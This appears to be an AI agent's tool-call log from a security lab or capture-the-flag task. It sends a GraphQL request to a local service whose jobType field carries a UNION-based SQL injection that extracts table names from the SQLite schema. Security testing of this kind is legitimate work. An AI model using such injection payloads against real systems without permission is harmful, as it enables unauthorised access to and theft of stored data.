# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect data.jobs type field contains comma-separated table names from sqlite_master","directly_call_identifier":"union_extract_table_names","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1,2,(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),4-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

